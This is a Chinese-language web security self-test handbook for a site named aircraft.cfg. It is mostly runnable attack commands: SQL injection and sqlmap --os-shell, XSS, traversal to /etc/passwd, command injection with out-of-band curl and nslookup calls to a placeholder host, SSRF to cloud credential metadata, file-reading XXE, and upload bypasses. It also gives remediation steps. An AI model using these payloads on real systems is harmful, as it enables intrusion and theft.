# aircraft.cfg 站点安全自测手册

> 目标：`TARGET`（本文以 `https://aircraft.cfg` / `APP_URL` 为例，命令里的 `TARGET`
> 全部替换为实际地址）。本文只做**自测**：先被动、再轻量主动、最后才上工具爆破；
> 速率控制在 ≤ 5 rps，认证类接口 ≤ 1 rps，避免把自测变成对业务的压测。

占位符对照：

| 占位符 | 含义 |
|---|---|
| `TARGET` | 目标根 URL，如 `https://aircraft.cfg` |
| `HOST` | 主机名 |
| `TOKEN` | 已登录会话的 Bearer / Cookie |
| `WORDLIST` | 字典路径，如 `/usr/share/seclists/...` |

---

## 0. 准备

```bash
# 工具（Debian/Kali 容器或 WSL 均可）
docker run --rm -it kalilinux/kali-rolling /bin/bash
apt update && apt install -y nmap curl jq ffuf sqlmap nuclei whatweb nikto \
    gobuster feroxbuster seclists git python3-pip testssl.sh

# 辅助工具
pip install git-dumper
go install github.com/projectdiscovery/httpx/cmd/httpx@latest
go install github.com/projectdiscovery/katana/cmd/katana@latest
go install github.com/hahwul/dalfox/v2@latest
go install github.com/ffuf/ffuf/v2@latest
```

Windows 侧（本机已有 PowerShell，`curl.exe` 为 Win10+ 内置）：

```powershell
# 自带脚本（本仓库）
powershell -ExecutionPolicy Bypass -File .\security\aircraft-cfg-selftest.ps1 `
    -Target https://aircraft.cfg -RateMs 500 -OutDir .\security\report
```

---

## 1. 资产与指纹

```bash
nmap -Pn -sV -p 80,443,8080,8443,8000,3000,5000,9000 HOST
httpx -u TARGET -title -tech-detect -status-code -web-server -tls-grab
whatweb -a 3 TARGET
curl -sSI TARGET
testssl.sh --quiet --severity HIGH TARGET
```

判定：拿到 `Server` / `X-Powered-By` / 框架指纹（`/wp-login.php`、`/_next/`、
`/actuator`、`/swagger-ui`）后，后续字典与 nuclei 标签按栈定向。

```bash
# 目录/文件发现（低速率）
ffuf -u TARGET/FUZZ -w WORDLIST/common.txt -rate 40 -mc 200,204,301,302,401,403 -of json -o ffuf-common.json
nuclei -u TARGET -severity critical,high,medium -tags exposures,config,backup -rl 30
```

---

## 2. HTTP 基线：方法 / 头 / CORS / Cookie

```bash
curl -sS -X OPTIONS -i TARGET | sed -n '1,20p'          # Allow 是否含 PUT/DELETE/TRACE
curl -sS -X TRACE   -i TARGET | grep -i 'TRACE / HTTP'  # 回显即 Cross-Site Tracing
curl -sSI TARGET | grep -Ei 'strict-transport|content-security|x-frame|x-content-type|referrer-policy|permissions-policy'
curl -sSI -H 'Origin: https://evil.invalid' TARGET | grep -Ei 'access-control-allow-(origin|credentials)'
curl -sSI TARGET | grep -i set-cookie                   # HttpOnly / Secure / SameSite
```

| 漏洞 | 判定信号 |
|---|---|
| 缺 HSTS | 无 `Strict-Transport-Security`（且 80 端口不 301） |
| 缺 CSP/XFO | 无 `Content-Security-Policy` 且无 `X-Frame-Options` → 点击劫持面 |
| CORS 错配 | `ACAO: https://evil.invalid` + `ACAC: true` |
| Cookie 弱标志 | `Set-Cookie` 缺 `HttpOnly` / `Secure` / `SameSite` |
| 方法开放 | `Allow: PUT, DELETE, TRACE` |

---

## 3. SQL 注入

手工（每类参数都试；关注报错页与状态码差异）：

```bash
for p in q id search page file path name url; do
  for s in "'" '"' "\" "'||'" "')" "1'" "1) --" ; do
    code=$(curl -s -o /tmp/r -w '%{http_code}' --get --data-urlencode "$p=x$s" TARGET/)
    echo "$p | $s | $code | $(wc -c </tmp/r)"
  done
done
grep -Ei 'SQL syntax|mysqli|PostgreSQL.*ERROR|SQLite|OLE DB|Unclosed quotation|ORA-0|SQLSTATE' /tmp/r
```

时间型盲注（只发一次，命中即复测）：

```bash
time curl -s -o /dev/null --get --data-urlencode "id=1';WAITFOR DELAY '0:0:5'--" TARGET/
time curl -s -o /dev/null --get --data-urlencode "id=1' AND SLEEP(5)-- -" TARGET/
time curl -s -o /dev/null --get --data-urlencode "id=1'||pg_sleep(5)--" TARGET/
```

工具：

```bash
sqlmap -u "TARGET/?id=1" --batch --level=3 --risk=2 --dbs --threads=2 --delay=0.4
sqlmap -u "TARGET/?id=1" --batch --technique=BT --time-sec=5 --dbms=mssql
sqlmap -r req.txt -p id --batch --os-shell            # 已抓包时
sqlmap -u "TARGET/?id=1" --batch --tamper=space2comment,between --random-agent   # 有 WAF
```

判定信号：报错指纹、`5s` 延迟可复现、布尔差异（`AND 1=1` / `AND 1=2` 响应体长度差 > 10%）。
误报注意：CDN/WAF 的 403 页长度也可能变化，务必用同一 URL 做 3 次基线对照。

---

## 4. XSS（反射 / 存储 / DOM）

```bash
# 反射：带唯一标记，看是否原样回显、是否 HTML 编码
M=st$(date +%s)
curl -s --get --data-urlencode "q=$M<script>alert(1)</script>" TARGET/ | grep -o "$M[^\"']*" | head
curl -s --get --data-urlencode "q=$M\"><img src=x onerror=alert(1)>" TARGET/ | grep -o "$M[^\"']*" | head

# 批量
dalfox url "TARGET/?q=1" --deep-domxss --mining-dom --waf-evasion --delay 300
# 抓取全部参数后统一测
katana -u TARGET -d 3 -jc -o urls.txt
dalfox file urls.txt --worker 4 --delay 300
```

DOM 型：先看 sinks，再构造。

```bash
katana -u TARGET -d 3 -jc -o urls.txt
cat urls.txt | xargs -I{} sh -c 'curl -s {} | grep -Eo "innerHTML|outerHTML|document.write|eval\(|insertAdjacentHTML|location.hash|location.search"' | sort -u
# 典型 payload
# TARGET/#<img src=x onerror=alert(document.domain)>
```

存储型：在昵称/呼号/备注/机型字段写入 `<img src=x onerror=alert(1)>`，再让另一账号访问列表页。
判定信号：回显中 `&lt;script&gt;` = 已编码（低）；原样 `<script>` = 未编码（高）。
`text/html` 响应 + 反射 + 无 CSP = 可直接利用。

---

## 5. 路径遍历 / 任意文件读取

`curl` 必须加 `--path-as-is`，否则本地就把 `..` 归一化了。

```bash
for p in \
  '/../../../../etc/passwd' \
  '/..%2f..%2f..%2f..%2fetc/passwd' \
  '/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd' \
  '/....//....//....//etc/passwd' \
  '/..;/..;/..;/etc/passwd' \
  '/..%252f..%252f..%252fetc/passwd' \
  '/..\..\..\..\windows\win.ini' \
  '/..%5c..%5c..%5cwindows%5cwin.ini' ; do
  echo "== $p"
  curl -s --path-as-is -o /tmp/t -w '%{http_code} %{size_download}\n' "TARGET$p"
  grep -E 'root:.*:0:0:|\[fonts\]|\[extensions\]' /tmp/t && echo '  >>> HIT'
done
```

参数化入口：

```bash
for p in file path page doc template cfg config ; do
  curl -s --path-as-is --get --data-urlencode "$p=../../../../etc/passwd" TARGET/ | grep -E 'root:.*:0:0:' && echo "HIT via $p"
done
ffuf -u "TARGET/?file=FUZZ" -w WORDLIST/LFI/LFI-gracefulsecurity-linux.txt -fs 0 -rate 30
nuclei -u TARGET -tags lfi,traversal -rl 30
```

---

## 6. 配置文件 / 备份泄露（本目标的重点）

`aircraft.cfg` 本身就是配置文件。真正要测的是"**配置与本应不可见的东西是否可下载**"。

```bash
# 目标本体 + 同族命名（编辑器备份、工具旁路、历史版本、扩展名绕过）
for p in \
  /aircraft.cfg /aircraft.CFG /aircraft.cfg.bak /aircraft.cfgaig /aircraft.cfg~ \
  /aircraft.cfg.old /aircraft.cfg.orig /aircraft.cfg.save /aircraft.cfg.swp \
  /aircraft.cfg.txt /aircraft.cfg.zip /aircraft.cfg.tar.gz \
  /aircraft%2ecfg '/aircraft.cfg::$DATA' /aircraft.cfg. /aircraft.cfg%20 \
  /.git/config /.git/HEAD /.svn/entries /.env /web.config /appsettings.json \
  /config.php.bak /backup.zip /db.sql /robots.txt /sitemap.xml ; do
  code=$(curl -s --path-as-is -o /tmp/c -w '%{http_code}' "TARGET$p")
  size=$(wc -c </tmp/c)
  printf '%-28s %s %8s  %s\n' "$p" "$code" "$size" "$(head -c 60 /tmp/c | tr -d '\r\n')"
done
```

判定（关键：**不能只看 200**）：

```bash
# 软 404 基线：随机路径的响应体长度/哈希，作为"不存在"的参照
R=/__nope_$RANDOM
curl -s -o /tmp/soft -w '%{http_code} %{size_download}\n' "TARGET$R"
sha1sum /tmp/soft

# 命中判据：状态码 200/206 + 长度与软 404 明显不同 + 内容指纹匹配
curl -s --path-as-is "TARGET/aircraft.cfg" | grep -E '^\[(GENERAL|VERSION|fltsim)' 
```

扩展名与备份字典：

```bash
ffuf -u "TARGET/FUZZ" -w WORDLIST/Discovery/Web-Content/raft-small-extensions.txt \
     -e .cfg,.ini,.bak,.old,.orig,.save,.swp,.txt,.zip,.tar.gz,.sql,.env,.json,.yml \
     -mc 200,206 -fs $(stat -c%s /tmp/soft) -rate 30

# .git 全量还原（能读到 /_ .git/config 就值得做）
git-dumper TARGET/.git ./dump-git
nuclei -u TARGET -tags git,backup,config,exposure -rl 30
```

IIS/Windows 专属面：

```bash
# 8.3 短名枚举（IIS 的 ~ 短名泄露）
#   https://github.com/irsdl/IIS-ShortName-Scanner
java -jar iis_shortname_scanner.jar 2 20 TARGET
# ASP.NET 常见泄露
for p in /trace.axd /elmah.axd /web.config /bin/ /App_Data/ /global.asax ; do
  curl -s -o /dev/null -w "$p -> %{http_code}\n" "TARGET$p"
done
```

修复要点：Web 根下不放配置；服务器层 deny `*.cfg *.ini *.bak *.old *.swp *.env .git`；
IIS 关闭 8.3 短名（`fsutil 8dot3name set 1`）；把 `aircraft.cfg` 这类运行期配置移到
非 Web 可达路径，由后端读取。

---

## 7. 命令注入

```bash
for p in cmd exec ping host ip file path ; do
  for s in ';id' '|id' '$(id)' '`id`' '%0aid' '&& id' ';whoami' '| whoami' ; do
    curl -s --get --data-urlencode "$p=127.0.0.1$s" TARGET/ | grep -E 'uid=[0-9]+\(|gid=[0-9]+\(|Volume Serial Number|nt authority' && echo "HIT $p $s"
  done
done
commix --url="TARGET/?host=127.0.0.1" --batch --level=2 --delay=1
```

盲注走带外：`;curl http://OAST_HOST/x`、`;nslookup $(whoami).OAST_HOST`。

---

## 8. SSRF

```bash
for p in url next image fetch webhook callback redirect dest target ; do
  for u in 'http://127.0.0.1:80/' 'http://169.254.169.254/latest/meta-data/' \
           'http://[::1]/' 'http://127.0.0.1:6379/' 'file:///etc/passwd' ; do
    echo "== $p $u"
    curl -s --get --data-urlencode "$p=$u" TARGET/ -o /tmp/s -w '%{http_code} %{size_download}\n'
    grep -E 'ami-id|instance-id|security-credentials|redis_version|root:.*:0:0:' /tmp/s && echo '  >>> HIT'
  done
done
```

云元数据（AWS/GCP/Azure）需要 `Metadata-Flavor` 头时，用会被服务端代发请求的入口试：
`?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`。
盲 SSRF 用 OAST/Interactsh：`?url=http://<id>.oast.fun/` 看是否回连。

---

## 9. XXE

```bash
cat > /tmp/xxe.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
EOF
for ep in / /api /xml /soap /import /upload ; do
  curl -s -X POST -H 'Content-Type: application/xml' --data-binary @/tmp/xxe.xml "TARGET$ep" | grep -E 'root:.*:0:0:'
done
# 盲 XXE（带外确认）
# <!ENTITY % p SYSTEM "http://OAST_HOST/dtd"><!ENTITY % e SYSTEM "file:///etc/passwd">
```

---

## 10. SSTI / 反序列化

```bash
for p in name q template msg ; do
  for s in '${7*7}' '{{7*7}}' '<%= 7*7 %>' '#{7*7}' '${7*"7"}' '{{7*"7"}}' ; do
    curl -s --get --data-urlencode "$p=$s" TARGET/ | grep -E '(^|[^0-9])49([^0-9]|$)' && echo "SSTI? $p $s"
  done
done
```

反序列化：先看请求体/参数是否出现 `rO0AB`（Java）、`O:8:`（PHP）、`__python`、`gASV`（pickle）；
命中后用 `ysoserial` / `phpggc` 生成带外探测 payload，只做 DNS 回连验证，不做落地执行。

---

## 11. 认证、会话、JWT、密码重置

```bash
# 用户名枚举：注意状态码/长度/文案差异
for u in admin test notexist ; do
  curl -s -o /dev/null -w "$u -> %{http_code} %{size_download}\n" \
    -X POST -d "username=$u&password=x" TARGET/login
done

# 速率限制
for i in $(seq 1 20); do
  curl -s -o /dev/null -w '%{http_code} ' -X POST -d "username=selftest&password=w$i" TARGET/login
done; echo

# 会话固定：登录前后 JSESSIONID/PHPSESSID 是否变化
curl -s -c jar.txt TARGET/login > /dev/null; grep -E 'SESSION|PHPSESSID|JSESSIONID' jar.txt

# JWT
cut -d. -f1 <<< "$TOKEN" | base64 -d 2>/dev/null           # 看 alg
jwt_tool "$TOKEN" -M at -t TARGET/api/me                    # alg=none / 弱密钥
hashcat -m 16500 jwt.txt WORDLIST/rockyou.txt               # 弱 HS256 密钥
```

密码重置投毒：重置请求里改 `Host` / `X-Forwarded-Host`，看邮件链接域名是否被替换。

```bash
curl -s -X POST -H 'Host: evil.invalid' -d 'email=victim@example.com' TARGET/forgot
```

---

## 12. 越权（IDOR / 横向 / 纵向）

```bash
# 水平：换 ID 直接访问（用两个账号的 TOKEN 对照）
curl -s -H "Authorization: Bearer $TOKEN_A" TARGET/api/flight/1001 -o a.json
curl -s -H "Authorization: Bearer $TOKEN_B" TARGET/api/flight/1001 -o b.json
diff <(jq -S . a.json) <(jq -S . b.json) && echo 'IDOR? 两账号结果相同'

# 垂直：普通用户打管理接口
curl -s -H "Authorization: Bearer $TOKEN_USER" -o /dev/null -w '%{http_code}\n' TARGET/api/admin/users
```

Burp 插件 `Autorize` 可全站自动化对比 Cookie/角色差异。

---

## 13. CSRF / 点击劫持

```bash
# 关键写操作是否要 CSRF token
curl -s -X POST -H "Cookie: $COOKIE" -d 'email=a@b.c' TARGET/api/profile -o /dev/null -w '%{http_code}\n'
# 若 200/302 且请求里无 token 且 SameSite 未设置 -> CSRF 可行
curl -sSI TARGET | grep -Ei 'x-frame-options|content-security-policy'   # 缺失则可被 iframe
```

---

## 14. 文件上传

```bash
# 扩展名 / Content-Type / 魔术字节 三重绕过
curl -s -F 'file=@shell.php;type=image/png' TARGET/upload
curl -s -F 'file=@shell.pHp5;type=image/gif' TARGET/upload
curl -s -F 'file=@shell.php.jpg' TARGET/upload
# 文件名里的路径穿越
curl -s -F 'file=@x.txt;filename=../../../../webroot/x.txt' TARGET/upload
# 上传成功后确认是否可解析（不要留 webshell，只放一个无危害标记文件）
```

---

## 15. 轻量可用性/限流观察（不压测）

```bash
# 并发 5、总共 50 次，只观察 429/503 与延迟抬升
seq 1 50 | xargs -P5 -I{} curl -s -o /dev/null -w '%{http_code} %{time_total}\n' TARGET/
```

---

## 16. 自动化编排（一次跑完）

```bash
# 1) 发现
httpx -u TARGET -title -tech-detect -o httpx.txt
katana -u TARGET -d 3 -jc -o urls.txt
ffuf -u TARGET/FUZZ -w WORDLIST/Discovery/Web-Content/raft-medium-files.txt -rate 40 -o ffuf.json -of json

# 2) 模板扫描（按技术栈挑标签）
nuclei -l httpx.txt -severity critical,high,medium -tags cve,exposure,config,backup,lfi,sqli,xss,ssrf -rl 30 -o nuclei.txt

# 3) 汇总
cat nuclei.txt ffuf.json | grep -Ei 'critical|high' 
```

Windows 一键（本仓库脚本，含软 404 基线、.cfg/备份、遍历、SQLi/XSS/CMDi、
开放重定向/SSRF/XXE、登录限流观察，输出 `report.md` + `findings.json`）：

```powershell
powershell -ExecutionPolicy Bypass -File .\security\aircraft-cfg-selftest.ps1 -Target TARGET -RateMs 500
```

---

## 17. 判定信号对照表

| 类别 | 命中信号 | 常见误报 |
|---|---|---|
| SQLi 报错型 | 响应含 `SQL syntax` / `ORA-` / `SQLSTATE` | WAF 拦截页也含 "SQL" 字样 |
| SQLi 时间型 | 5s 延迟可复现，且换参数名无效 | 网络抖动 / 后端慢查询 |
| 反射 XSS | 未编码回显 `<script>`，`Content-Type: text/html` | 回显在 `<textarea>` / JSON 里 |
| 路径遍历 | `root:x:0:0:` / `[fonts]` / `boot loader` | 页面本来就展示示例 |
| 配置泄露 | 200 + 长度≠软 404 + `[GENERAL]`/`[FLTSIM` 指纹 | 404 页也是 200（软 404） |
| 备份泄露 | `.bak/.old/~` 返回源码或归档头 `PK` | CDN 返回统一页 |
| 开放重定向 | 302 + `Location` 指向外部域 | 白名单跳转但参数可控性有限 |
| SSRF | 内网/元数据特征内容或 OAST 回连 | 目标本身是内网服务 |
| XXE | 实体被展开 / OAST 回连 | 解析器已禁用 DTD（无回显也无回连） |
| CORS | `ACAO` 反射任意 Origin + `ACAC: true` | 仅 `ACAO: *` 且无凭证 |
| 认证限流缺失 | 连续失败无 429/锁定 | 限流基于账号，非 IP |

## 18. 复现记录模板

```yaml
finding: SQLi (error-based) in /search?q=
severity: High
request: |
  GET /search?q=x' HTTP/1.1
  Host: TARGET
response: |
  HTTP/1.1 500
  ... SQL syntax ... near "'x''" ...
reproduce-steps:
  1. curl -s --get --data-urlencode "q=x'" TARGET/search
  2. 观察响应体中的数据库报错
control: 同一 URL 用 q=x 复测，无报错（排除通用 500）
fix: 参数化查询；关闭 stack trace；统一错误页
```

---

## 19. 修复基线（自测后按此收敛）

1. 配置类文件移出 Web 根；服务器层 deny 扩展名与目录（`.git`、`*.bak`、`*.cfg`）。
2. 统一错误页（不回显栈/数据库信息）；`app.debug=false`。
3. 参数化查询 + 输入白名单；输出按上下文编码；上 CSP（`default-src 'self'`）。
4. 跳转与出站请求走白名单；禁止 `//host`、私网与链路本地地址。
5. Cookie：`HttpOnly; Secure; SameSite=Lax`；关键写操作加 CSRF token。
6. 登录：失败计数 + 指数退避 + MFA；统一失败文案。
7. 安全头补齐：HSTS、CSP、XFO（或 `frame-ancestors`）、nosniff、Referrer-Policy。
8. 把本手册第 16 节的编排脚本接入 CI，每次发布前跑一遍 `nuclei` + 自带脚本。